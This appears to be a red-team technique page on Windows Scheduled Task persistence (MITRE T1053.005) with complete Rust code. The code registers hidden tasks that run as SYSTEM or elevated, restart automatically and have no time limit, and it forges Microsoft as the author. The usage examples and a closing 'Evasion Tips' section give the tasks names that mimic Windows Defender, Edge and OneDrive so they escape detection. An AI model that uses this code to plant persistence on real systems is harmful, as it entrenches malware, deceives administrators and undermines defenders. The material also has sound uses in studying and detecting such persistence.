# Scheduled Task Persistence (Rust)

## Overview

Create Windows Scheduled Tasks using the Task Scheduler COM API. Tasks can be triggered by various events and run at different privilege levels.

- **MITRE ATT&CK**: T1053.005
- **Language**: Rust (`windows` crate, Task Scheduler COM interface)
- **Privilege**: Admin required for STARTUP/LOGON/LOCK/UNLOCK triggers; USER level only valid for DAILY trigger (and user must NOT be in Administrators group)
- **Trigger types**: STARTUP, LOGON, UNLOCK, LOCK, DAILY

## Trigger Types

| Trigger | Constant | Description | Privilege |
|---------|----------|-------------|-----------|
| `STARTUP` | `TASK_TRIGGER_BOOT` | System boot | Admin |
| `LOGON` | `TASK_TRIGGER_LOGON` | Any user logon | Admin |
| `UNLOCK` | `TASK_SESSION_UNLOCK` | Session unlock | Admin |
| `LOCK` | `TASK_SESSION_LOCK` | Session lock | Admin |
| `DAILY` | `TASK_TRIGGER_DAILY` | Daily at specified time | User or Admin |

## Privilege Levels

| Level | Behavior |
|-------|---------|
| `USER` | Non-elevated, runs as current user. Only valid with DAILY trigger. Fails if user is in Administrators group. |
| `ADMIN` | Elevated, runs as current user with highest run level |
| `SYSTEM` | Runs as SYSTEM account using `TASK_LOGON_SERVICE_ACCOUNT` |

## Key Task Settings (Stealth-focused)

```rust
settings.SetStartWhenAvailable(VARIANT_TRUE)?;       // Run even if missed
settings.SetDisallowStartIfOnBatteries(VARIANT_FALSE)?;
settings.SetStopIfGoingOnBatteries(VARIANT_FALSE)?;
settings.SetExecutionTimeLimit(&BSTR::from("PT0S"))?; // No execution time limit
settings.SetAllowHardTerminate(VARIANT_FALSE)?;
settings.SetHidden(VARIANT_TRUE)?;                    // Hide from Task Scheduler UI
settings.SetRunOnlyIfIdle(VARIANT_FALSE)?;
settings.SetRestartInterval(&BSTR::from("PT1M"))?;   // Restart on failure
settings.SetRestartCount(3)?;
```

## Complete Rust Implementation

```rust
use anyhow::{Context, Result};
use windows::core::{Interface, BSTR};
use windows::Win32::Foundation::{VARIANT_FALSE, VARIANT_TRUE};
use windows::Win32::System::Com::{
    CoCreateInstance, CoInitializeEx, CoUninitialize, CLSCTX_INPROC_SERVER, COINIT_MULTITHREADED,
};
use windows::Win32::System::TaskScheduler::{
    IAction, IActionCollection, IDailyTrigger, IExecAction, IPrincipal, IRegistrationInfo,
    ISessionStateChangeTrigger, ITaskDefinition, ITaskFolder, ITaskService, ITaskSettings,
    ITrigger, ITriggerCollection, TaskScheduler, TASK_ACTION_EXEC, TASK_CREATE_OR_UPDATE,
    TASK_LOGON_INTERACTIVE_TOKEN, TASK_LOGON_SERVICE_ACCOUNT, TASK_RUNLEVEL_HIGHEST,
    TASK_SESSION_LOCK, TASK_SESSION_UNLOCK, TASK_TRIGGER_BOOT, TASK_TRIGGER_DAILY,
    TASK_TRIGGER_LOGON, TASK_TRIGGER_SESSION_STATE_CHANGE,
};
use windows::Win32::System::Variant::VARIANT;

fn create_scheduled_task(
    task_name: &str,
    program_path: &str,
    arguments: Option<&str>,
    trigger: &str,       // "STARTUP", "LOGON", "LOCK", "UNLOCK", "DAILY"
    priv_level: &str,    // "USER", "ADMIN", "SYSTEM"
    daily_time: Option<(u16, u16)>,  // (hour, minute) for DAILY
) -> Result<()> {
    unsafe {
        let hr = CoInitializeEx(None, COINIT_MULTITHREADED);
        if hr.is_err() { anyhow::bail!("CoInitializeEx failed: {:?}", hr); }

        let task_service: ITaskService =
            CoCreateInstance(&TaskScheduler, None, CLSCTX_INPROC_SERVER)
                .context("Failed to create TaskScheduler")?;

        let var_empty = VARIANT::default();
        task_service.Connect(&var_empty, &var_empty, &var_empty, &var_empty)
            .context("Failed to connect to Task Scheduler")?;

        let root_folder: ITaskFolder = task_service.GetFolder(&BSTR::from("\\"))
            .context("Failed to get root folder")?;

        let task_def: ITaskDefinition = task_service.NewTask(0)
            .context("Failed to create task definition")?;

        // Registration info
        let reg_info: IRegistrationInfo = task_def.RegistrationInfo()?;
        reg_info.SetAuthor(&BSTR::from("Microsoft Corporation"))?;
        reg_info.SetDescription(&BSTR::from("Windows Maintenance Task"))?;

        // Principal (privilege level)
        let principal: IPrincipal = task_def.Principal()?;
        if priv_level == "ADMIN" || priv_level == "SYSTEM" {
            principal.SetRunLevel(TASK_RUNLEVEL_HIGHEST)?;
        }

        // Settings (stealth)
        let settings: ITaskSettings = task_def.Settings()?;
        settings.SetStartWhenAvailable(VARIANT_TRUE)?;
        settings.SetDisallowStartIfOnBatteries(VARIANT_FALSE)?;
        settings.SetStopIfGoingOnBatteries(VARIANT_FALSE)?;
        settings.SetExecutionTimeLimit(&BSTR::from("PT0S"))?;
        settings.SetAllowHardTerminate(VARIANT_FALSE)?;
        settings.SetHidden(VARIANT_TRUE)?;
        settings.SetRunOnlyIfIdle(VARIANT_FALSE)?;
        settings.SetRestartInterval(&BSTR::from("PT1M"))?;
        settings.SetRestartCount(3)?;

        // Trigger
        let triggers: ITriggerCollection = task_def.Triggers()?;
        let trigger_type = match trigger {
            "STARTUP" => TASK_TRIGGER_BOOT,
            "LOGON"   => TASK_TRIGGER_LOGON,
            "DAILY"   => TASK_TRIGGER_DAILY,
            _         => TASK_TRIGGER_SESSION_STATE_CHANGE, // LOCK / UNLOCK
        };
        let trig: ITrigger = triggers.Create(trigger_type)?;

        if trigger == "UNLOCK" || trigger == "LOCK" {
            let session_trig: ISessionStateChangeTrigger = trig.cast()?;
            let state = if trigger == "UNLOCK" { TASK_SESSION_UNLOCK } else { TASK_SESSION_LOCK };
            session_trig.SetStateChange(state)?;
        }

        if trigger == "DAILY" {
            let daily_trig: IDailyTrigger = trig.cast()?;
            daily_trig.SetDaysInterval(1)?;
            if let Some((h, m)) = daily_time {
                let now = chrono::Local::now();
                let boundary = format!("{:04}-{:02}-{:02}T{:02}:{:02}:00",
                    now.format("%Y"), now.format("%m"), now.format("%d"), h, m);
                daily_trig.SetStartBoundary(&BSTR::from(boundary.as_str()))?;
            }
        }

        // Action
        let actions: IActionCollection = task_def.Actions()?;
        let action: IAction = actions.Create(TASK_ACTION_EXEC)?;
        let exec_action: IExecAction = action.cast()?;
        exec_action.SetPath(&BSTR::from(program_path))?;
        if let Some(args) = arguments {
            exec_action.SetArguments(&BSTR::from(args))?;
        }

        // Register task
        let bstr_name = BSTR::from(task_name);
        if priv_level == "SYSTEM" {
            let var_system = VARIANT::from(BSTR::from("SYSTEM"));
            root_folder.RegisterTaskDefinition(
                &bstr_name, &task_def, TASK_CREATE_OR_UPDATE.0,
                &var_system, &var_empty, TASK_LOGON_SERVICE_ACCOUNT, &var_empty,
            )?;
        } else {
            root_folder.RegisterTaskDefinition(
                &bstr_name, &task_def, TASK_CREATE_OR_UPDATE.0,
                &var_empty, &var_empty, TASK_LOGON_INTERACTIVE_TOKEN, &var_empty,
            )?;
        }

        println!("[+] Task \"{}\" created | {} | {}", task_name, trigger, priv_level);
        CoUninitialize();
        Ok(())
    }
}
```

## Cargo.toml Dependencies

```toml
[dependencies]
anyhow = "1"
chrono = "0.4"

[dependencies.windows]
version = "0.58"
features = [
    "Win32_System_Com",
    "Win32_System_TaskScheduler",
    "Win32_System_Variant",
    "Win32_Foundation",
    "Win32_Security",
    "Win32_System_SystemServices",
]
```

## Usage Examples

```rust
// Startup task running as SYSTEM
create_scheduled_task("WindowsDefenderHealth", "C:\\Windows\\Tasks\\agent.exe",
    None, "STARTUP", "SYSTEM", None)?;

// Daily task at 08:30 (can run as USER on non-admin account)
create_scheduled_task("OneDriveSync", "C:\\Users\\Public\\sync.exe",
    Some("--background"), "DAILY", "ADMIN", Some((8, 30)))?;

// Logon trigger, elevated
create_scheduled_task("MicrosoftEdgeUpdate", "C:\\ProgramData\\edge_helper.exe",
    None, "LOGON", "ADMIN", None)?;

// Unlock trigger (fires when user unlocks workstation)
create_scheduled_task("WlanHelper", "C:\\agent.exe", None, "UNLOCK", "ADMIN", None)?;
```

## Cleanup

```powershell
# Delete scheduled task
schtasks /delete /tn "WindowsDefenderHealth" /f

# PowerShell
Unregister-ScheduledTask -TaskName "WindowsDefenderHealth" -Confirm:$false

# List all tasks (find yours)
schtasks /query /fo LIST /v | findstr /i "Task Name"
Get-ScheduledTask | Where-Object { $_.TaskName -like "*your*" }
```

## Evasion Tips

- Use task names matching legitimate Windows tasks: `MicrosoftEdgeUpdate`, `OneDrive Reporting Task`, `WindowsDefenderHealthMonitor`
- Set `Hidden = VARIANT_TRUE` to hide from Task Scheduler GUI
- SYSTEM trigger avoids user-context detection artifacts
- Place task in `\Microsoft\Windows\` subfolder path for legitimacy
